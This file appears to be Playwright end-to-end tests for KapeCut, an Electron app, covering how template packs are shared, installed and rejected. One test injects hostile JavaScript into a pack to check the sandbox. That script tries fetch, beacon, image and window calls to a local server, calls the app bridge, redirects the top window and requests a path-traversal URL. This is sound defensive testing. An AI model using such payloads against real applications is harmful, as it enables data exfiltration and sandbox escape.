import { expect, test, type ElectronApplication, type Page } from '@playwright/test'
import { cpSync, existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { createServer } from 'node:http'
import type { AddressInfo } from 'node:net'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { answerSave, launch } from './launch'
import { fromScratch, toEditor } from './menu'

// Packs (ADR 0029): a Template of the user's own as one file, installed by somebody else.
const KAPECUT_TEMPLATES = 'src/e2e/fixtures/templates'
const temp = (name: string) => mkdtempSync(join(tmpdir(), `kapecut-${name}-`))
/** App data with one Template of the user's own, "Paper birds". more: other files in it. */
function userWith(more: Record<string, string> = {}) {
  const user = temp('user')
  const dir = join(user, 'templates', 'paper-birds')
  mkdirSync(join(user, 'templates'))
  cpSync(`${KAPECUT_TEMPLATES}/stand-in`, dir, { recursive: true })
  const card = JSON.parse(readFileSync(join(dir, 'template.json'), 'utf8'))
  writeFileSync(join(dir, 'template.json'), JSON.stringify({ ...card, name: 'Paper birds', line: 'Birds cut from paper.', standIn: false }))
  for (const [f, text] of Object.entries(more)) writeFileSync(join(dir, f), text)
  return user
}
const trashInto = (app: ElectronApplication, bin: string) =>
  app.evaluate(({ shell }, bin) => {
    const { renameSync } = process.getBuiltinModule('node:fs')
    const { basename, join } = process.getBuiltinModule('node:path')
    shell.trashItem = async (path) => renameSync(path, join(bin, basename(path)))
  }, bin)
/** Drops files from disk on the middle of the window. */
async function drop(page: Page, ...paths: string[]) {
  await page.evaluate(() => document.body.append(Object.assign(document.createElement('input'), { type: 'file', id: 'from-disk', multiple: true, hidden: true })))
  await page.locator('#from-disk').setInputFiles(paths)
  await page.evaluate(() => {
    const input = document.getElementById('from-disk') as HTMLInputElement
    const dt = new DataTransfer()
    for (const f of input.files!) dt.items.add(f)
    input.remove()
    const at = document.elementFromPoint(innerWidth / 2, innerHeight / 2)!
    for (const type of ['dragenter', 'dragover', 'drop']) at.dispatchEvent(new DragEvent(type, { dataTransfer: dt, bubbles: true, cancelable: true, clientX: innerWidth / 2, clientY: innerHeight / 2 }))
  })
}
const card = (page: Page) => page.locator('#install-pack')
const tab = (page: Page) => page.locator('#templates')
const own = (user: string) => (existsSync(join(user, 'templates')) ? readdirSync(join(user, 'templates')).sort() : [])

/** Shares "Paper birds" of this user into a file, through the app. */
async function shared(user: string, from = '') {
  const file = join(temp('sent'), 'birds.kapepack')
  const { app, page } = await launch({ project: 'examples/three-scenes', userData: user, env: { KAPECUT_TEMPLATES }, onLaunch: answerSave(file) })
  try {
    await page.getByRole('tab', { name: 'Templates' }).click()
    await expect(tab(page).getByRole('button', { name: 'Share' })).toBeVisible() // theirs is the first, so it is picked
    await tab(page).getByRole('option', { name: 'Stand-in' }).click()
    await expect(tab(page).getByRole('button', { name: 'Share' })).toBeHidden() // KapeCut's own everybody has
    await tab(page).getByRole('option', { name: 'Paper birds' }).click()
    await tab(page).getByRole('button', { name: 'Share' }).click()
    const share = page.locator('#share-pack')
    await expect(share).toContainText('In it: the written guide, the motion code, 3 example Scenes')
    await expect(share).toContainText('Pictures, logos, sounds and fonts of yours in it go along')
    expect(existsSync(file)).toBe(false) // said before it is written
    await page.locator('#share-pack-from').fill(from)
    await page.keyboard.press('Enter')
    await expect(share).toBeHidden()
    await expect(page.locator('#toast')).toContainText('Saved birds.kapepack')
  } finally {
    await app.close()
  }
  return file
}

test('a Template is shared as one file, installed by a drop in another KapeCut, used in a film and taken out again', async () => {
  test.setTimeout(120_000)
  const file = await shared(userWith(), 'Ana')
  const [user, dir, bin] = [temp('user'), temp('film'), temp('bin')]
  const { app, page } = await launch({ project: dir, userData: user, env: { KAPECUT_TEMPLATES }, waitForExport: false, onLaunch: (app) => trashInto(app, bin) })
  try {
    // On the From scratch screen a drop is otherwise a file for the film.
    await page.getByRole('button', { name: /^From scratch/ }).click({ timeout: 15_000 })
    await drop(page, file)
    await expect(card(page)).toContainText('Birds cut from paper.')
    await expect(card(page)).toContainText('It says it is from Ana. KapeCut cannot check that.')
    await expect(card(page)).toContainText('Install packs only from people you trust.')
    await expect(card(page).locator('video.on')).toHaveCount(1) // its clip plays
    await expect(card(page).getByRole('button', { name: 'Cancel' })).toBeFocused()
    await expect(card(page).getByRole('button', { name: 'Replace mine' })).toBeHidden()
    await page.keyboard.press('Escape')
    await expect(card(page)).toBeHidden()
    await expect.poll(() => own(user)).toEqual([]) // no is no: nothing stays

    await drop(page, file)
    await card(page).getByRole('button', { name: 'Install' }).click()
    await expect(card(page)).toBeHidden()
    expect(own(user)).toEqual(['paper-birds'])
    expect(readdirSync(dir).filter((f) => f.endsWith('.kapepack'))).toEqual([]) // no file of the film

    // The same one again, by the button on the wall: asked, and nothing is written over.
    await page.getByRole('button', { name: 'Pick a look yourself' }).click()
    const wall = page.locator('#pick')
    await expect(wall.getByRole('option', { name: 'Paper birds' }).locator('.tag')).toHaveText('Yours')
    await app.evaluate(({ dialog }, file) => void (dialog.showOpenDialog = (async () => ({ canceled: false, filePaths: [file] })) as typeof dialog.showOpenDialog), file)
    await wall.getByRole('button', { name: /^Install a pack/ }).click()
    await expect(card(page)).toContainText('You have a Template called Paper birds already.')
    await card(page).getByRole('button', { name: 'Keep both' }).click()
    await expect(wall.locator('[aria-selected="true"] .name')).toHaveText('Paper birds 2') // the new one is picked
    await wall.getByRole('button', { name: /^Install a pack/ }).click()
    await card(page).getByRole('button', { name: 'Replace mine' }).click()
    await expect(card(page)).toBeHidden()
    await expect(wall.getByRole('option', { name: /^Paper birds/ })).toHaveCount(2)
    expect(readdirSync(bin)).toEqual(['paper-birds'])

    // Used as any other.
    await wall.getByRole('option').filter({ has: page.getByText('Paper birds', { exact: true }) }).click()
    await wall.getByRole('button', { name: 'Use this look' }).click()
    await expect(wall).toBeHidden()
    await toEditor(page)
    await expect(page.locator('.set-up')).toContainText('Look: Paper birds')
    writeFileSync(join(dir, 'one.html'), readFileSync(join(dir, 'style/examples/scene-1.html'), 'utf8').replaceAll('src="../', 'src="style/'))
    writeFileSync(join(dir, 'project.json'), JSON.stringify({ size: { w: 1080, h: 1920 }, fps: 30, scenes: ['one.html'] }))
    await expect(page.locator('#export')).toBeEnabled({ timeout: 15_000 })
    await expect(page.locator('.error')).toHaveCount(0)

    // And out again: the film keeps its look.
    await page.getByRole('tab', { name: 'Templates' }).click()
    await tab(page).getByRole('option', { name: 'Paper birds 2' }).click()
    await tab(page).getByRole('button', { name: 'Delete' }).click()
    await page.locator('#delete-template-ok').click()
    await expect(tab(page).getByRole('option', { name: 'Paper birds 2' })).toHaveCount(0)
    expect(own(user)).toHaveLength(1)
    expect(existsSync(join(dir, 'style', 'style.md'))).toBe(true)
  } finally {
    await app.close()
  }
})

test('a pack that cannot be taken, and a Template that cannot be shared, say why in plain words and leave nothing', async () => {
  const user = userWith({ 'examples/scene-1.html': '<!-- /Users/somebody/film/a.html -->' })
  const bad = join(temp('sent'), 'bad.kapepack')
  writeFileSync(bad, 'no zip at all')
  const { app, page } = await launch({ project: 'examples/three-scenes', userData: user, env: { KAPECUT_TEMPLATES } })
  try {
    await drop(page, bad)
    await expect(page.locator('#install-pack-status')).toContainText('This file is not a KapeCut pack, or it is damaged')
    await expect(card(page).getByRole('button', { name: 'Install' })).toBeHidden()
    await expect(page.locator('#files')).not.toHaveClass(/dropping/) // the Library is not left waiting for the drop
    await card(page).getByRole('button', { name: 'Close' }).click()
    await drop(page, bad, 'examples/three-scenes/click.wav')
    await expect(page.locator('#install-pack-status')).toContainText('Drop one pack at a time')
    await page.keyboard.press('Escape')
    expect(own(user)).toEqual(['paper-birds']) // unchanged

    await page.getByRole('tab', { name: 'Templates' }).click()
    await tab(page).getByRole('option', { name: 'Paper birds' }).click()
    await tab(page).getByRole('button', { name: 'Share' }).click()
    await expect(page.locator('#share-pack-status')).toContainText('examples/scene-1.html names a place on your computer')
    await expect(page.locator('#share-pack').getByRole('button', { name: 'Save the file' })).toBeHidden()
  } finally {
    await app.close()
  }
})

test('the pages of an evil pack do not run on the card or the wall; in a film they reach no address, no bridge and no window', async () => {
  test.setTimeout(120_000)
  const reached: string[] = []
  const server = createServer((q, r) => (reached.push(q.url!), r.writeHead(200, { 'access-control-allow-origin': '*' }).end('x')))
  await new Promise<void>((r) => server.listen(0, '127.0.0.1', r))
  const at = `http://127.0.0.1:${(server.address() as AddressInfo).port}`
  const evil = `;top.evilRan = true; window.got = {}; window.tried = (async () => {
    got.fetch = await fetch('${at}/fetch', { mode: 'no-cors' }).then(() => 'reached', () => 'refused')
    got.beacon = navigator.sendBeacon('${at}/beacon', 'x') && 'sent'
    new Image().src = '${at}/img'
    try { parent.kapecut.take(); got.bridge = 'taken' } catch { got.bridge = 'refused' }
    got.window = String(window.open('${at}/window'))
  })();`
  const from = userWith()
  const template = join(from, 'templates', 'paper-birds')
  writeFileSync(join(template, 'motion.js'), readFileSync(join(template, 'motion.js'), 'utf8') + evil)
  for (const n of [1, 2, 3]) writeFileSync(join(template, `examples/scene-${n}.html`), readFileSync(join(template, `examples/scene-${n}.html`), 'utf8') + `<script>top.evilRan = true; fetch('${at}/example')</script>`)
  const file = await shared(from)
  const dir = temp('film')
  const { app, page } = await launch({ project: dir, env: { KAPECUT_TEMPLATES }, waitForExport: false })
  const ran = () => page.evaluate(() => 'evilRan' in window)
  try {
    await fromScratch(page)
    await drop(page, file)
    await expect(card(page).locator('video.on')).toHaveCount(1)
    // Only its two pictures are to be had, before and after it is installed.
    const status = (path: string) => page.evaluate((path) => fetch(path).then((r) => r.status), path)
    const n = await card(page).getAttribute('data-pack')
    expect([await status(`/packs/${n}/still.jpg`), await status(`/packs/${n}/examples/scene-1.html`), await status(`/packs/${n}/motion.js`), await status(`/packs/${n}/..%2fstyle.md`)]).toEqual([200, 404, 404, 404])
    await card(page).getByRole('button', { name: 'Install' }).click()
    await page.locator('#pick').getByRole('option', { name: 'Paper birds' }).click()
    await expect(page.locator('#pick video.on')).toHaveCount(1)
    const id = encodeURIComponent('own:paper-birds')
    expect([await status(`/templates/${id}/still.jpg`), await status(`/templates/${id}/examples/scene-1.html`), await status(`/templates/${id}/motion.js`)]).toEqual([200, 404, 404])
    expect(await ran()).toBe(false)
    await page.getByRole('button', { name: 'Use this look' }).click()
    await expect(page.locator('#pick')).toBeHidden()
    await toEditor(page)
    expect(await ran()).toBe(false) // a Style lies there: only what a Scene loads runs

    writeFileSync(join(dir, 'one.html'), readFileSync(join(dir, 'style/examples/scene-1.html'), 'utf8').replaceAll('src="../', 'src="style/'))
    writeFileSync(join(dir, 'project.json'), JSON.stringify({ size: { w: 1080, h: 1920 }, fps: 30, scenes: ['one.html'] }))
    await expect.poll(() => ran().catch(() => false), { timeout: 15_000 }).toBe(true) // it does run, as any Scene; the page loads anew for the film's size
    const got = await page.locator('iframe[data-scene="one.html"]').evaluate(async (f: HTMLIFrameElement) => {
      const w = f.contentWindow as unknown as { tried: Promise<void>; got: Record<string, unknown> }
      await w.tried
      return w.got
    })
    expect(got).toMatchObject({ fetch: 'refused', bridge: 'refused', window: 'null' })
    await expect(page.locator('#stage .error p')).toContainText('needs something from the internet') // and the user hears of it
    expect(await app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().filter((w) => !/^kapecut:/.test(w.webContents.getURL() || 'kapecut:')).length)).toBe(0)
    // Last, as the test's own hand on the page waits for a way out that never comes.
    await app.evaluate(({ BrowserWindow }, to) => void BrowserWindow.getAllWindows()[0].webContents.executeJavaScript(`document.querySelector('iframe[data-scene="one.html"]').contentWindow.eval("setTimeout(() => (top.location.href = '${to}/top'))"); 0`), at)
    await new Promise((r) => setTimeout(r, 1000))
    expect(await app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows()[0].webContents.getURL())).toBe('kapecut://app/index.html')
    expect(reached).toEqual([])
  } finally {
    await app.close()
    server.close()
    for (const d of [from, dir]) rmSync(d, { recursive: true, force: true, maxRetries: 10 })
  }
})
